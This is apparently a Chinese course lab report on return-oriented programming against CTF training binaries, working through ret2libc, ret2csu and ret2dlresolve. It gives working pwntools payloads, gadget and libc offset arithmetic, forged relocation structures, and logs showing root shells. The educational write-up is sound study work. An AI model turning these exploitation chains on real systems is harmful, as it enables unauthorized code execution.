## 8.2 栈平衡

如果直接写：

```text
[A × 112] [gets@plt] [buf2] [system@plt] ...
```

`gets` 返回后会跳到 `buf2`（因为 `get` 的返回地址槽就是 `buf2`），而不是 `system@plt`。需要把 `gets` 的参数 `buf2` 从栈上弹掉，再进入 `system`。程序里不一定有 `add esp, 4; ret`，但通常有 `pop ebx; ret`。`pop ebx` 把 `buf2` 弹进 `ebx`（这个值之后用不到），`ret` 就落到 `system@plt`，效果等价于 `add esp, 4; ret`。

完整链：

```text
[A × 112]
[gets@plt] [pop ebx; ret] [buf2]
[system@plt] [0xdeadbeef] [buf2]
```

## 8.3 payload 与运行

```python
pop_ebx = 0x804843D
payload = flat([
    b"A" * 112,
    p32(elf.plt["gets"]), p32(pop_ebx), p32(0x804A080),
    p32(elf.plt["system"]), p32(0xDEADBEEF), p32(0x804A080),
])
p.sendline(payload)
p.sendline(b"/bin/sh")
```

运行结果：

```text
[*] gets@plt = 0x8048460, system@plt = 0x8048490
[*] pop ebx; ret = 0x804843d, buf2 = 0x804a080
...
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2libc2
```

## 8.4 讨论

ret2libc2 的核心是“用已有函数写数据，再调用它”。它不依赖 `/bin/sh` 字符串，因此同一手法可以用于写任意命令、任意参数。要注意 `gets` 读到换行才返回，所以第二个 `sendline(b"/bin/sh")` 必须单独一行；如果把 `/bin/sh` 和后续命令粘在同一行，`gets` 会把整行写进 `buf2`，`system` 执行的就是整行命令，而不是单纯的 `/bin/sh`。本实验在 AUTO 模式下先发 `/bin/sh`，等系统接管 stdin 后再发 `id`，就是为了避免这个混淆。

# 9 ret2libc3

## 9.1 题目与保护

ret2libc3 把 `system` 和 `/bin/sh` 都删掉了，只留下 `gets`。要获得 shell，必须先泄露 libc 地址，再计算 `system` 与 `/bin/sh` 的运行时地址。靶场是 32 位、No PIE、Partial RELRO、NX，ASLR 开启。

`checksec`：`NX enabled`、`No PIE`、`Partial RELRO`、`No canary`。

## 9.2 泄露 __libc_start_main

`__libc_start_main` 是程序启动时由 libc 调用的函数，它的 GOT 表项在程序运行后已经被解析为 libc 中的真实地址。`puts` 可以输出这个地址：

```text
[A × 112]
[puts@plt] [_start] [__libc_start_main@got]
```

`puts` 打印 4 字节地址后返回 `_start`，程序重新执行 `main`，于是可以第二次溢出。`puts` 输出的是字符串，不是定长数据；地址的 4 个字节后面可能紧跟 GOT 中的其他字节，直到遇到 NUL。因此不能简单 `recvline`，而要精确 `recv(4)`，再用第二个提示同步。`basic/ret2libc3/exploit.py` 的处理是：

```python
leak = u32(p.recv(4))
base = leak - libc.symbols["__libc_start_main"]
p.recvuntil(b"Can you find it !?")   # 等 _start 重跑 main
p.sendline(stage2)
```

## 9.3 libc 基址与偏移

libc 的 ASLR 只随机化基址，页内偏移固定。已知 `__libc_start_main` 在 libc 中的偏移为 `0x1ade0`，则：

```text
libc_base = leaked - 0x1ade0
system    = libc_base + 0x41780
/bin/sh   = libc_base + 0x18e363
```

这些偏移可以用 `readelf -s /lib/i386-linux-gnu/libc.so.6` 或 pwntools 的 `libc.symbols`/`libc.search` 得到。不同版本的 libc 偏移不同，不能用错。报告中的运行结果：

```text
[*] leaked __libc_start_main = 0x40852de0
[*] libc base = 0x40838000
[*] maps: 40838000-40851000 ... /usr/lib/i386-linux-gnu/libc-2.31.so
[*] libc base = 0x40838000, system = 0x40879780, /bin/sh = 0x409c6363
```

`/proc/<pid>/maps` 的 libc 起始地址与计算出的 `0x40838000` 一致，说明泄露和偏移都对。注意：容器用 qemu-user 运行 32 位程序，libc 的映射地址在 `0x408xxxxx` 附近，而不是原生 Linux 上常见的 `0xf7xxxxxx`；这是模拟层的地址空间布局，不影响“基址 + 偏移”的算法。

## 9.4 第二次劫持

第二次溢出只需要：

```text
[A × 112] [system] [0xdeadbeef] [binsh]
```

运行结果：

```text
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2libc3
```

## 9.5 libc 版本匹配与工具

ret2libc3 的准确性完全依赖 libc 版本。本实验使用容器内的 glibc 2.31，与课件第 45 页的 `libc6-i386 v2.31` 对齐。真实 CTF 中如果拿不到靶机 libc，可以用 libc-database、LibcSearcher 等工具按“符号名 + 低 12 位偏移”匹配；但这些工具依赖数据库完整性，且新版 libc 的符号偏移变化较大，不能保证一次命中。本实验选择“已知 libc 直接算”的路线，是为了把重点放在 ROP 链本身，而不是工具调用。

另一个常见问题是 `puts` 的输出没有 NUL 终止。如果直接用 `recvline`，可能把后续提示一起读进来；如果只 `recv(4)`，又可能把多余字节留在缓冲区，影响第二次 `sendline` 的时序。本实验用“精确取 4 字节 + `recvuntil` 第二个提示”的方式解决，并在报告中保留了这个失败尝试。

# 10 中级 ROP：ret2csu

## 10.1 题目与保护

中级部分选择 CTF-wiki medium-rop 中的 ret2csu，靶场是 hitcon level5。它是 64 位、No PIE、仅开启 NX 的 ELF，`vulnerable_function` 中有一个明显的栈溢出：

```asm
400566 <vulnerable_function>:
  400566: push   rbp
  400567: mov    rbp,rsp
  40056a: add    rsp,0xffffffffffffff80
  40056e: lea    rax,[rbp-0x80]
  400572: mov    edx,0x200
  400577: mov    rsi,rax
  40057a: mov    edi,0x0
  40057f: call   400440 <read@plt>
  400584: nop
  400585: leave
  400586: ret
```

`buf` 在 `rbp-0x80`，返回地址在 `rbp+8`，偏移为 `0x88 = 136`。程序里既没有 `system`，也没有 `/bin/sh`，但有 `write`、`read` 的 PLT，以及 `__libc_csu_init` 的通用 gadget。

`checksec`：`amd64-64-little`、`NX enabled`、`No PIE (0x400000)`、`Partial RELRO`、`No canary`。

## 10.2 为什么需要 ret2csu

64 位 System V 调用约定用寄存器传参：`rdi`、`rsi`、`rdx`、`rcx`、`r8`、`r9`。如果程序里没有足够的 `pop rdi; ret`、`pop rsi; ret`、`pop rdx; ret`，就很难直接调用 `write(1, got, 8)` 这样的函数。`__libc_csu_init` 是 GCC 为 C 程序生成的初始化函数，几乎每个动态链接的 x86-64 程序都有；它的尾部可以弹出 6 个寄存器，中部可以把 `r13/r14/r15d` 放进 `rdx/rsi/rdi`，并间接调用 `[r12+rbx*8]`。这就是 ret2csu 的通用性来源。

关键片段：

```asm
400600: mov rdx,r13
400603: mov rsi,r14
400606: mov edi,r15d
400609: call QWORD PTR [r12+rbx*8]
40060d: add rbx,0x1
400611: cmp rbx,rbp
400614: jne 400600
400616: add rsp,0x8
40061a: pop rbx
40061b: pop rbp
40061c: pop r12
40061e: pop r13
400620: pop r14
400622: pop r15
400624: ret
```

如果设置 `rbx=0`、`rbp=1`，那么 `rbx+1 == rbp`，`cmp` 后会跳过循环，继续执行 `add rsp,0x8; pop...; ret`。`add rsp,0x8` 是为了丢弃 `call` 压入的返回地址；随后 6 个 `pop` 是填充，最后 `ret` 到下一个地址。

## 10.3 三阶段利用

目标是 `execve("/bin/sh", NULL, NULL)`，但程序里没有 `execve` 的 PLT，也没有 `/bin/sh`。分三步：

1. `write(1, write@got, 8)` 泄露 `write` 的运行时地址，算出 libc base，进而得到 `execve` 地址。
2. `read(0, bss, 16)` 把 `execve` 地址和 `/bin/sh\0` 写入 bss。
3. `execve(bss+8, NULL, NULL)`，其中 `bss` 处存的是 `execve` 地址，`bss+8` 处是字符串。

每一步都返回 `main`，重新触发 `read`，所以可以分三次发送 payload。

![图 8　ret2csu：csu gadget 与三阶段利用](figures/fig06_ret2csu.png)

`csu` 辅助函数：

```python
OFFSET = 0x88
CSU_FRONT = 0x400600
CSU_END = 0x40061A

payload = flat([
    b"A" * OFFSET,
    p64(CSU_END),
    p64(rbx), p64(rbp), p64(r12), p64(r13), p64(r14), p64(r15),
    p64(CSU_FRONT),
])
payload += b"B" * 0x38 + p64(last)
```

`0x38` 是 `add rsp,0x8` 加 6 个 `pop` 的总长度（8 + 48 = 56 = 0x38），之后才是下一个返回地址。

三个阶段的调用参数：

| 阶段 | r12（调用目标） | rdi/r15d | rsi/r14 | rdx/r13 | 返回 |
| --- | --- | --- | --- | --- | --- |
| 1 | `write@got` | 1 | `write@got` | 8 | `main` |
| 2 | `read@got` | 0 | `bss` | 16 | `main` |
| 3 | `bss`（存放 execve） | `bss+8` | 0 | 0 | `main` |

第 3 阶段调用的是 `[bss]`，即第 2 阶段写入的 `execve` 地址；参数 `rdi=bss+8` 指向 `/bin/sh`。

## 10.4 运行结果

```text
[*] write@got = 0x601018, read@got = 0x601020, bss = 0x601040
[*] csu front = 0x400600, csu end = 0x40061a
[*] 阶段 1：write(1, write@got, 8) 泄露 libc
[*] leaked write = 0x7fffff6e6280
[*] libc base = 0x7fffff5d8000, execve = 0x7fffff6bb170
[*] 阶段 2：read(0, bss, 16) 写入 execve 地址与 /bin/sh
[*] 阶段 3：execve(bss+8, NULL, NULL)
...
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2csu
```

## 10.5 讨论与改进

ret2csu 的优点是通用：只要程序有 `__libc_csu_init`，就能在缺少 `pop rdi/rsi/rdx` 的情况下控制前三个参数。缺点是 payload 较长（每阶段约 0x100 字节），如果漏洞的读入长度有限，就需要拆分或提前控制 `rbx/rbp` 来缩短。CTF-wiki 的 medium-rop 页面还讨论了“提前控制 rbx/rbp”“多次利用”等改进，本实验的 payload 在 `read` 的 0x200 字节限制内，因此采用最直接的三阶段写法。

另一个细节是 libc 版本。靶场目录里附带了一个 2.23 的 `libc.so.6`，但容器实际加载的是 2.31。本实验没有强行 `LD_PRELOAD` 旧 libc，而是用“泄露 `write` + 本机 libc 偏移”的方式计算 `execve`；这样 exploit 不依赖靶场附带的 libc 文件，只需要保证运行环境和 `LIBC` 指向的 libc 一致。报告中的 `leaked write` 与 `libc base` 是一次具体运行的结果，ASLR 会改变它们，但 `write`/`execve` 的偏移关系不变。

## 10.6 栈布局的算术与调试要点

`csu` payload 的每一段都有明确用途，长度可以逐段相加：

| 区段 | 长度（字节） | 作用 |
| --- | --- | --- |
| `A × 0x88` | 136 | 填满 `buf[128]` + saved rbp |
| `csu_end` | 8 | `pop rbx/rbp/r12/r13/r14/r15` 的入口 |
| 六个寄存器值 | 48 | 依次是 rbx、rbp、r12、r13、r14、r15 |
| `csu_front` | 8 | 进入 gadget 中部，设置 rdx/rsi/rdi 并 call |
| `0x38` 填充 | 56 | `add rsp,8` + 6 个 `pop` 的消耗 |
| `last` | 8 | 下一阶段的 `main` 或返回地址 |
| 合计 | 264（0x108） | 小于漏洞 `read` 的 0x200 |

`0x38` 不是随手填的：`call [r12+rbx*8]` 会压入 8 字节返回地址，`csu_front` 末尾的 `add rsp,8` 先丢掉它，随后 `pop rbx/rbp/r12/r13/r14/r15` 再吃掉 48 字节，合计 56 = 0x38。少填或多填都会让最后的 `ret` 落到错误位置。

在 `0x400609`（`call [r12+rbx*8]`）处，三个阶段期望的寄存器如下：

| 阶段 | rdi（r15d） | rsi（r14） | rdx（r13） | r12 | rbx / rbp |
| --- | --- | --- | --- | --- | --- |
| 1 | 1 | `write@got` | 8 | `write@got` | 0 / 1 |
| 2 | 0 | `bss` | 16 | `read@got` | 0 / 1 |
| 3 | `bss+8` | 0 | 0 | `bss` | 0 / 1 |

`mov edi,r15d` 会把 `rdi` 的高 32 位清零，所以第 3 阶段的 `rdi=bss+8` 仍然是完整的 64 位地址；`rbp=1` 是让 `cmp rbx,rbp` 在 `rbx` 从 0 加到 1 后相等，从而跳出 `jne` 循环。如果 `rbp` 不为 1，gadget 会继续执行 `call [r12+rbx*8]`，很容易跳到非法地址。

## 10.7 与 ret2libc 的对照

ret2libc1/2/3 是 32 位、用栈传参，只需要控制 `[esp]`/`[esp+4]`；ret2csu 是 64 位、用寄存器传参，难点从“排栈”变成“找能写 rdi/rsi/rdx 的 gadget”。本题没有 `pop rdi; ret` 之类的短 gadget，所以借用了编译器生成的 `__libc_csu_init`；如果程序编译时把这个函数优化掉，ret2csu 就不成立，需要改用 `pop rdi; ret`、ret2dlresolve 或 SROP。这也是本实验把 ret2csu 作为“中级”、把 ret2dlresolve 作为“高级”的原因：前者依赖编译器留下的通用代码，后者依赖动态链接器的实现细节。

# 11 高级 ROP：ret2dlresolve

## 11.1 题目与目标

高级部分选择 CTF-wiki advanced-rop 中的 ret2dlresolve，靶场是 2015-XDCTF-pwn200（`main.c`）。它是 32 位、No PIE、Partial RELRO、NX，`vuln` 中 `read(0, buf, 0x100)` 存在栈溢出，缓冲区在 `ebp-0x6c`，返回地址偏移 112。

这个题目没有 `system`，也没有 `/bin/sh`，甚至没有明显的 libc 泄露点（只有 `write`/`read`，但我们可以不用）。目标是不泄露 libc，直接欺骗动态链接器，让它把 `system` 解析出来。

`checksec`：`i386-32-little`、`NX enabled`、`No PIE`、`Partial RELRO`、`No canary`。

## 11.2 动态链接器的解析过程

第一次调用某个 libc 函数时，PLT 桩的 GOT 表项还指向“解析路径”：

```asm
; 以 read@plt 为例
jmp *read@got
push reloc_index
jmp plt0
```

`plt0` 把 `link_map` 压栈，跳到 `_dl_runtime_resolve(link_map, reloc_index)`。解析器从 `link_map` 的 `.dynamic` 中取出：

- `DT_SYMTAB`：动态符号表 `.dynsym`
- `DT_STRTAB`：动态字符串表 `.dynstr`
- `DT_JMPREL`：PLT 重定位表 `.rel.plt`
- `DT_VERSYM`：符号版本表 `.gnu.version`

然后：

1. 用 `reloc_index` 定位 `Elf32_Rel`，取出 `r_offset` 和 `r_info`。
2. `r_info >> 8` 得到符号下标，定位 `Elf32_Sym`。
3. `st_name` 是相对 `DT_STRTAB` 的偏移，用来取符号名字符串。
4. 用符号名在 libc 中查找地址，写回 `r_offset`，再跳过去执行。

如果程序是 Partial RELRO，`.dynamic` 是只读的，不能直接改 `DT_STRTAB`；但 `_dl_runtime_resolve` 并不检查 `reloc_index` 是否落在 `.rel.plt` 内，也不检查符号下标是否落在 `.dynsym` 内。我们可以把 `reloc_index` 指到 bss 中的伪造 `Elf32_Rel`，让 `r_info` 指向 bss 中的伪造 `Elf32_Sym`，`st_name` 指向 bss 中的伪造字符串 `"system"`。解析器会把这些“数据”当作合法的动态链接结构来用。

## 11.3 伪造布局

本实验的 bss 伪造区从 `base = 0x0804c828` 开始，布局如下：

![图 9　ret2dlresolve：在 bss 伪造重定位项、符号和字符串](figures/fig07_ret2dlresolve.png)

| 偏移 | 内容 | 作用 |
| --- | --- | --- |
| `base+0x00` | `plt0`、`reloc_index`、假返回、`/bin/sh` | 第二段 ROP 的头部 |
| `base+0x10` | `Elf32_Rel`（`r_offset=write@got`，`r_info=(index<<8)|7`） | 伪造重定位项 |
| `base+0x18` | 8 字节对齐填充 | 让 `fake_sym` 16 字节对齐 |
| `base+0x24` | `Elf32_Sym`（`st_name`、`st_info=0x12`） | 伪造符号 |
| `base+0x34` | `"system\0"` | 伪造字符串 |
| `base+0x80` | `"/bin/sh\0"` | system 的参数 |

第一段 ROP 只做两件事：把第二段 payload 读到 `base`，然后栈迁移到 `base`：

```python
rop = ROP(elf)
rop.read(0, base, 0x100)
rop.migrate(base)
stage1 = b"A" * 112 + rop.chain()
```

`migrate` 用 `pop ebp; ret` + `leave; ret` 把 `esp` 设到 `base`，第二段 payload 的第一个 dword 就是新的栈顶。第二段：

```text
[plt0] [reloc_index] [0xdeadbeef] [binsh]
[Elf32_Rel] [填充] [Elf32_Sym] ["system\0"] ... [binsh]
```

`_dl_runtime_resolve` 解析出 `system` 后，把它写回 `write@got`，然后跳到 `system`；此时栈上的 `[esp]` 是 `0xdeadbeef`，`[esp+4]` 是 `binsh`，正好符合 `system(binsh)` 的 cdecl 布局。

## 11.4 版本表：最容易踩的坑

glibc 的 `_dl_fixup` 在解析符号时会检查版本表：

```c
if (l->l_info[VERSYMIDX(DT_VERSYM)] != NULL) {
    const ElfW(Half) *vernum = (const void *)D_PTR(l, l_info[VERSYMIDX(DT_VERSYM)]);
    ElfW(Half) ndx = vernum[ELFW(R_SYM)(reloc->r_info)] & 0x7fff;
    version = &l->l_versions[ndx];
    if (version->hash == 0)
        version = NULL;
}
```

我们的伪造符号下标 `index` 很大（`0x464`），`VERSYM[index]` 会读到 `.gnu.version` 之外的只读数据。如果这个值是 2，`l_versions[2]` 是 `GLIBC_2.0`，解析器会拿版本名去匹配，可能失败或崩溃；如果这个值越界，`l_versions[ndx]` 可能访问非法地址。CTF-wiki 的教程通过调整 `base_stage`，让 `0x080487c2` 处的半字为 0，从而让 `version=NULL`。

本实验没有写死 `0x080487c2`，而是在 bss 范围内搜索：枚举 `base` 和 `off_sym`，要求

- `(base + off_sym - dynsym) % 16 == 0`（符号 16 字节对齐）；
- `VERSYM + 2*index` 处的 16 位值为 0 或 1（`l_versions[0/1].hash == 0`，`version=NULL`）；
- 伪造结构能放进 0x100 字节。

实现在 `advanced/ret2dlresolve/exploit.py` 的 `find_layout()` 中。本次运行选中的是：

```text
[*] bss = 0x804c028, base = 0x804c828
[*] VERSYM[0x464] = 0 -> version=NULL
[*] fake reloc @ 0x804c838, fake sym @ 0x804c84c, "system" @ 0x804c85c
[*] reloc_index = 0x44d4, r_info = 0x46407, st_name = 0x45b0
[*] stage1 = 144 bytes, stage2 = 136 bytes
```

这个搜索比固定地址更健壮：换一个编译器、换一个 `.gnu.version` 布局，脚本仍能找到可用的 `base`。

## 11.5 运行结果

```text
[*] Loading gadgets for '/lab/targets/main_partial_relro_32'
...
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2dlresolve
```

`LD_DEBUG=bindings` 可以用来观察动态链接器的绑定过程。在本次调试中，解析器最终打印了目标程序的 `normal symbol 'system'`；由于 `system` 返回后进程会跳到假返回地址并崩溃，这一行不保证每次都能完整落盘，因此报告把“布局日志 + 最终 shell”作为主证据，把 `LD_DEBUG` 作为辅助调试手段。

## 11.6 与工具实现的对比

CTF-wiki 的高级 ROP 页面给出了 roputils 和 pwntools 的实现；本实验选择手工构造，原因是：

- 手工构造能看清 `Elf32_Rel`、`Elf32_Sym`、`st_name`、`r_info`、`reloc_index` 的每个字段，理解“为什么这样写”。
- 工具封装隐藏了版本表、对齐、`base` 选择等细节；一旦环境变化，出错时很难定位。
- 手工版可以自适应搜索 `base`，而教程的固定 `0x080487c2` 只对某一份二进制成立。

工具版仍然值得作为对照：pwntools 的 `Ret2dlresolvePayload` 能自动生成伪造结构，roputils 提供 `rop.dl_resolve` 等接口；在真实比赛中，工具能节省时间，但前提是理解它们的假设（RELRO 类型、架构、`read` 长度、对齐）。

## 11.7 讨论

ret2dlresolve 是“高级”的典型代表：它不依赖 libc 泄露，而是利用动态链接器自身的信任模型。它的限制也很明显：

- 需要 Partial RELRO 或 No RELRO；Full RELRO 下 `.dynamic`/GOT 只读，伪造重定位会被挡住。
- 需要足够大的可写空间和控制栈的能力（本题用 read + leave; ret 迁移）。
- 需要理解目标 glibc 的版本检查；不同版本的 `_dl_fixup` 细节可能变化。
- 需要一个可调用的解析入口（PLT0）和一个可写 `r_offset`（GOT 槽）。

这些条件在本题中都满足，因此它比 ret2libc3 更“自给自足”，但也更依赖对 ELF 动态链接结构的理解。

# 12 防护矩阵与利用条件

把八个案例放在一起看，可以更清楚地看到“保护—原语—手法”的对应关系。下表中的“需要”不是指绕过该保护，而是指该手法成立所依赖的条件。

| 案例 | 需要控制的地址 | 需要泄露的地址 | 依赖的可写/可执行属性 | 关键保护 |
| --- | --- | --- | --- | --- |
| ret2text | 返回地址 | 无 | 代码段可执行 | No PIE，NX |
| ret2shellcode | 返回地址 + buf2 | 无 | buf2 可写可执行 | NX 关闭/数据段 RWE |
| ret2syscall | 返回地址 | 无 | 静态链接 gadget | No PIE，NX |
| ret2libc1 | 返回地址 | 无 | GOT/PLT 可解析 | Partial RELRO，NX |
| ret2libc2 | 返回地址 + buf2 | 无 | bss 可写 | Partial RELRO，NX |
| ret2libc3 | 返回地址 ×2 | `__libc_start_main` | GOT 可读，bss 可写 | ASLR，Partial RELRO |
| ret2csu | 返回地址 ×3 | `write` | bss 可写 | ASLR，No PIE，NX |
| ret2dlresolve | 返回地址 + bss | 无（不泄露 libc） | bss 可写，GOT 可写 | Partial RELRO，NX |

## 12.1 ASLR 与 PIE 的区别

ASLR 随机化的是“映射的基址”，包括栈、堆、mmap、libc；PIE 随机化的是可执行文件本身的基址。两者经常一起出现，但解决的问题不同：

- No PIE + ASLR：代码段地址固定，libc 地址随机。ret2text/ret2syscall/ret2libc1/2 的代码地址可以直接写死；ret2libc3/ret2csu 需要泄露 libc。
- PIE + ASLR：代码段和 libc 都随机，连 gadget 地址也需要泄露。本题没有 PIE，所以报告没有展开 PIE 绕过；如果靶场开启 PIE，需要先用 `puts`/`write` 泄露一个代码地址，再计算 gadget 的运行时地址。

## 12.2 RELRO 与 GOT

Partial RELRO 只保护 `.dynamic` 等节，GOT 仍然可写；Full RELRO 在启动时解析所有符号并把 GOT 设为只读。本题全部是 Partial RELRO，因此：

- ret2libc3 可以读 GOT 泄露地址（读不需要写）。
- ret2dlresolve 可以把解析结果写回 `write@got`，也可以伪造 `r_offset` 指向任意可写地址。

如果靶场是 Full RELRO，ret2dlresolve 的“写回 GOT”路径需要换目标（例如 `__free_hook`/`__malloc_hook` 在旧 glibc 中可写），或者改用其他手法；本报告不展开。

## 12.3 Canary 与 CET

本题靶场都没有 Canary，因此不需要处理“覆盖返回地址时破坏 cookie”的问题。真实程序中如果开启 Canary，通常需要先泄露 cookie，或者改用不覆盖返回地址的利用（例如函数指针、GOT 覆写）。本报告只在讨论中提到，不声称已经绕过。

CET/IBT/SHSTK 是较新的硬件/编译器保护。Ubuntu 20.04 的 gcc 可能默认生成 CET 标记，但靶场是老的预编译二进制；`ret2dlresolve` 的编译参数特意加了 `-fcf-protection=none`，目的是得到与教程一致的 PLT 布局，而不是“绕过 CET”。如果目标真的启用 IBT，间接跳转目标必须以 `endbr32/endbr64` 开头，ROP 链的很多 gadget 会失效；这属于本实验范围之外的题目。

## 12.4 超额完成情况

按课件要求逐项对照：

| 要求 | 本实验完成情况 |
| --- | --- |
| 复现课堂 4~5 种 ROP | 完成 6 种：ret2text、ret2shellcode、ret2syscall、ret2libc1/2/3 |
| 中高级 ROP 任选一题，正文 4 页以上 | 中级 ret2csu 与高级 ret2dlresolve 都完成；两节合计超过 10 页 |
| 32 位与 64 位 | 6 个 i386 + 1 个 amd64 + 1 个 i386 高级 |
| ASLR 泄露 | ret2libc3、ret2csu 都通过真实泄露计算基址 |
| 可复现 | Dockerfile、run.sh、collect_evidence.sh、run_all.py |
| 完整 Git 记录 | 按题目拆分提交，报告记录源码提交号 |
| 视频演示 | 另附《实验2A-视频录制指南.md》，由用户录制 |

# 13 失败复盘与工具对比

这一节记录实验过程中真实遇到的问题。它们比“最后一次成功”更有价值，因为下一次遇到同类靶场时，可以先检查这些点。

## 13.1 ret2shellcode：RW 与 RWX 的差异

最初的失败现象是：payload 发送后程序打印 `bye bye ~`，随后 `SIGSEGV`，没有 shell。检查 `/proc/<pid>/maps` 发现 `0x0804a080` 在 `rw-p` 页，而返回地址正好指向该页。根因不是偏移算错，而是 ctf-challenges 仓库的二进制数据段没有 `PF_X`。

处理方式不是“改 exploit 绕过”，而是先确认课堂环境到底假设了什么：课件第 27 页的 checksec 显示 `RWX`，说明课堂二进制在该段上带执行权限；当前仓库的二进制不带。于是用 `patch_rwx.py` 只改 `p_flags`，保留原二进制作对照。这个案例说明：**靶场二进制本身也是实验条件的一部分，必须核对哈希和 program header，不能只看源码。**

## 13.2 Apple Silicon 上的 gdb

在容器内直接 `gdb ./ret2text` 会报 `Couldn't get registers: Input/output error`。一开始怀疑是 seccomp/权限问题，加了 `--cap-add=SYS_PTRACE --security-opt seccomp=unconfined` 仍然失败；换成 64 位 level5 也一样。根因是 Apple Silicon 上的用户态模拟不支持 ptrace，而不是容器配置。

解决办法是用 qemu-user 的 gdbstub。这个绕行方案有一个坑：不要用 `/dev/tcp` 去“探活”端口，因为 qemu 的 gdbstub 只接受一个连接，探活会把真正的 gdb 挡在门外。`tools/gdb_qemu.sh` 里保留了这个注释，并用固定 `sleep 0.5` 后直接连接。调试 64 位程序时，栈指针要用 `$rsp` 而不是 `$esp`；脚本根据 ELF class 自动选择。

## 13.3 ret2libc3：输出没有 NUL，时序也会骗人

`puts` 打印的是以 NUL 结尾的字符串，但 GOT 表项只有 4 字节，后面紧跟其他 GOT 内容；如果这些字节没有 NUL，`puts` 会继续输出。第一次实现用 `recvline`，结果把地址和后续提示混在一起；后来改成 `recv(4)` 精确取地址，再 `recvuntil` 第二个 `Can you find it !?` 同步。另一次失败是第二次 `sendline` 发得太早，程序还没重新进入 `gets`，虽然数据在管道里不会丢，但 qemu 模拟下的时序不稳定；最终在第二次发送前等待提示，问题消失。

这个案例说明：**交互式 exploit 的“读到哪里、什么时候写”与 payload 本身同样重要。**

## 13.4 ret2csu：libc 版本与 `execve` 偏移

靶场目录附带了 2.23 的 libc，但容器实际加载 2.31。如果直接用附带 libc 的 `execve` 偏移，泄露出来的 `write` 地址减出来会得到错误的基址，第三阶段跳到错误地址。最终选择“泄露 `write` + 本机 libc 偏移”，并在 exploit 里断言 libc base 页对齐；如果读者用不同 libc，只需把 `LIBC` 指向对应文件，不需要改代码逻辑。

## 13.5 ret2dlresolve：版本表与对齐

最初按教程的固定 `base_stage` 和 `0x080487c2` 写，运行时在 `ld-linux.so.2` 中崩溃。原因是换了一份编译产物，`.gnu.version` 的地址和 `base_stage` 的对应关系变了，`VERSYM[index]` 不再落在 0 上。后来的实现改为搜索：

- 枚举 `base` 和 `off_sym`；
- 保证符号 16 字节对齐；
- 读取 `VERSYM + 2*index` 的半字，只接受 0/1；
- 保证伪造结构在 0x100 字节内。

另一个坑是 `base & 0xF` 的检查：一开始误以为 `base` 本身必须 16 字节对齐，结果把唯一可用的 `0x0804c828` 排除了。实际上需要对齐的是 `base + off_sym - dynsym`，不是 `base`。这个错误在 `find_layout()` 的注释里保留了下来。

## 13.6 工具对比

| 工具/方法 | 本实验用法 | 优点 | 局限 |
| --- | --- | --- | --- |
| ROPgadget | 搜索 `pop/int/string` | 快，输出直观 | 静态二进制 gadget 多，需要过滤 |
| pwntools `ROP` | 构造 `read`/`write` 链、`migrate` | 自动处理调用约定与对齐 | 复杂链可能生成多余 gadget |
| pwntools `ELF` | 读 PLT/GOT/符号/段权限 | 与 exploit 同一套 API | 依赖 ELF 结构完整 |
| 手工构造 | ret2dlresolve | 理解每个字段，可自适应 | 代码量大，易错 |
| 原生 gdb | 不适用于本环境 | 功能完整 | Apple Silicon 模拟不支持 ptrace |
| qemu gdbstub | 所有 gdb 证据 | 可用、可脚本化 | 只能单连接，速度慢 |
| libc-database/LibcSearcher | 未作为主路径 | 可匹配未知 libc | 数据库/网络依赖，偏移可能不准 |
| 本地 libc + 偏移 | ret2libc3、ret2csu | 精确、可复现 | 需要知道目标 libc 版本 |

## 13.7 本实验没有做的事

为了避免“看起来什么都做了”的误导，明确列出边界：

- 没有做 PIE 下的代码基址泄露；本题靶场都是 No PIE。
- 没有做 Canary 绕过；本题靶场都没有 Canary。
- 没有做远程利用；所有 exploit 都是 `process()` 本地运行，没有 `remote()`。
- 没有做 64 位 ret2dlresolve/SROP；高级部分选择的是 32 位 ret2dlresolve，已满足“高级 ROP 任选一题”。
- 没有做 Full RELRO 下的 GOT 保护绕过；本题是 Partial RELRO。
- 没有对现代 glibc 的 `__free_hook`/`__malloc_hook` 做堆利用；那是实验 2B 的范围。

这些边界不影响本实验的目标，但读者如果把 exploit 直接套到别的靶场，需要重新检查保护与 libc。

# 14 方法论与结论

## 14.1 一条可复用的分析路径

八道题的做法可以归纳为五步（图 10）：

![图 10　从保护/漏洞到可验证 ROP 链的方法](figures/fig09_methodology.png)

1. **侦察**：`file`、`checksec`、`readelf -h -l -S -d -r`，确认架构、链接方式、保护、可写/可执行段。
2. **找原语**：反汇编定位漏洞与偏移；找 gadget、PLT、GOT、可写 bss、字符串。
3. **构造链**：按调用约定排布栈；注意 gadget 弹出顺序、对齐、栈平衡、假返回地址。
4. **验证**：用 gdb/qemu gdbstub 看寄存器与栈；用 `AUTO=1` 跑出标记；用 `/proc/<pid>/maps` 交叉验证基址。
5. **复盘**：记录失败尝试、环境差异、可移植性边界；把命令、日志、哈希写进仓库。

## 14.2 How 比 What 重要

课件第 115 页的技术分享建议说“How 比 What 重要，要有不同解题思路的比较，要有 Best Practice 或方法论总结”。本报告尽量按这个标准写：

- 不只贴最终 exp，而是先解释“为什么需要这个 gadget/这个偏移”。
- ret2libc1/2/3 放在一起对照，说明“缺什么要素就用什么补”。
- ret2csu 与 ret2libc 对照，说明 64 位下为什么需要 csu。
- ret2dlresolve 与 ret2libc3 对照，说明“泄露 libc”与“欺骗链接器”是两条不同的路。
- 失败复盘单独成节，保留 RW/RWX、ptrace、版本表等真实问题。

## 14.3 结论

本实验在 Ubuntu 20.04 / glibc 2.31 的 amd64 容器中完成：

- 6 个基础 ROP 全部拿到 shell，`evidence/verify.json` 中 `all_passed: true`。
- 中级 ret2csu 完成三阶段 write/read/execve。
- 高级 ret2dlresolve 在 Partial RELRO、glibc 2.31 下完成伪造重定位与符号解析。
- 所有 exploit 都由 `tools/run_all.py` 重跑，日志、保护矩阵、反汇编、gdb 记录、哈希都已归档。
- 报告中的 payload 偏移、gadget 地址、libc 偏移都有对应的证据文件，不依赖“记忆中的数字”。

实验的额外收获是环境层面：Apple Silicon 上的 amd64 容器不能直接用 ptrace，但 qemu-user 的 gdbstub 仍然可以提供寄存器级调试；ctf-challenges 仓库的 ret2shellcode 二进制与课堂 PPT 的数据段权限不一致，必须用 program header 解释，而不是把失败归因于 exploit。把这些差异写清楚，比多背几个 gadget 更有价值。

## 14.4 合规与边界

